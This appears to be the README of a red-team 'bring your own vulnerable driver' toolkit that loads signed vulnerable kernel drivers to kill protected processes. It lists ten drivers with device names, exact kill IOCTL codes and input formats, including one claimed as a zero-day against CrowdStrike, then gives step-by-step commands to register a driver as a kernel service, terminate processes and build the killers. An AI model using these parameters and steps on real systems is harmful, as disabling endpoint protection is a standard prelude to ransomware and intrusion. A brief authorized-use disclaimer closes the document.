# Terminator — Red Team Process Killer (BYOVD)

Kernel-mode process killers: load a vulnerable signed driver, kill protected
processes from user mode via the driver's kill IOCTL.

## Layout

```
src/      # C++ sources — one killer per driver (terminator_<Variant>.cpp)
driver/   # vulnerable drivers (.sys) + wbmf_module.dll (xhunter2 dependency)
bin/      # verified killers (victim really killed, 12.12.2026) + victim.exe
```

## Verified killers (bin/)

| Killer | Driver | Device | Kill IOCTL / input |
|---|---|---|---|
| `terminator_kvcore.exe` | `kvcore.sys` (Jiangmin AV, CVE-2026-19193) | `\KvCorePortX0` (filter port) | `FilterSendMessage`, cmd 0x1D |
| `terminator_Alinubx.exe` | `Alinubx.sys` | `\\.\Alinubx` | `0x222024`, DWORD PID + exit code |
| `terminator_DCRCVDrv.exe` | `DCRCVDrv.sys` | `\\.\DCRCVDRV_U` | `0x2205C0`, DWORD PID |
| `terminator_eb.exe` | `eb.sys` | `\\.\eb` | `0x222024`, DWORD PID |
| `terminator_GoFly64.exe` | `GoFly64.sys` | `\\.\GoFly` | `0x12227A`, DWORD PID |
| `terminator_PoisonX.exe` | `PoisonX.sys` (MS HCP, 0day vs CrowdStrike) | `\\.\{F8284233-48F4-4680-ADDD-F8284233}` | `0x22E010`, decimal PID string |
| `terminator_wsftprm.exe` | `wsftprm.sys` (CVE-2023-52271) | `\\.\Warsaw_PM` | `0x22201C`, 1036 B, PID @0 |
| `terminator_NSecKrnl.exe` | `NSecKrnl.sys` (CVE-2025-68947) | `\\.\NSecKrnl` | `0x2248E0`, QWORD PID (driver always returns `STATUS_UNSUCCESSFUL` — kill still happens) |
| `terminator_ZYArKit.exe` | `ZYArKit.sys` | `\\.\ZyArk` | `0x22CEF0`, 2108 B buffer |
| `terminator_Truesight.exe` | `truesight.sys` | `\\.\TrueSight` | `0x22E044`, DWORD PID |

All share the same CLI:

```
<killer>.exe -proc <name1> [name2 ...]
```

## Quick start (admin)

```bat
cd bin
start victim.exe
sc.exe create kvcore type= kernel start= demand binPath= "..\driver\kvcore.sys"
sc.exe start kvcore
terminator_kvcore.exe -proc victim.exe
sc.exe stop kvcore & sc.exe delete kvcore
```

Service name can be anything (device name is fixed in the driver); `binPath`
must point to the matching `.sys` from `driver/`.

## Build

MinGW-w64 (g++), one file per driver:

```
g++ src\terminator_<Variant>.cpp -o bin\terminator_<Variant>.exe ^
  -Oz -ffunction-sections -fdata-sections ^
  -static -static-libgcc -static-libstdc++ -Wl,--gc-sections -W
```

## Disclaimer

For authorized security research and red team exercises only. The drivers are
intentionally flawed and must never be deployed in production.
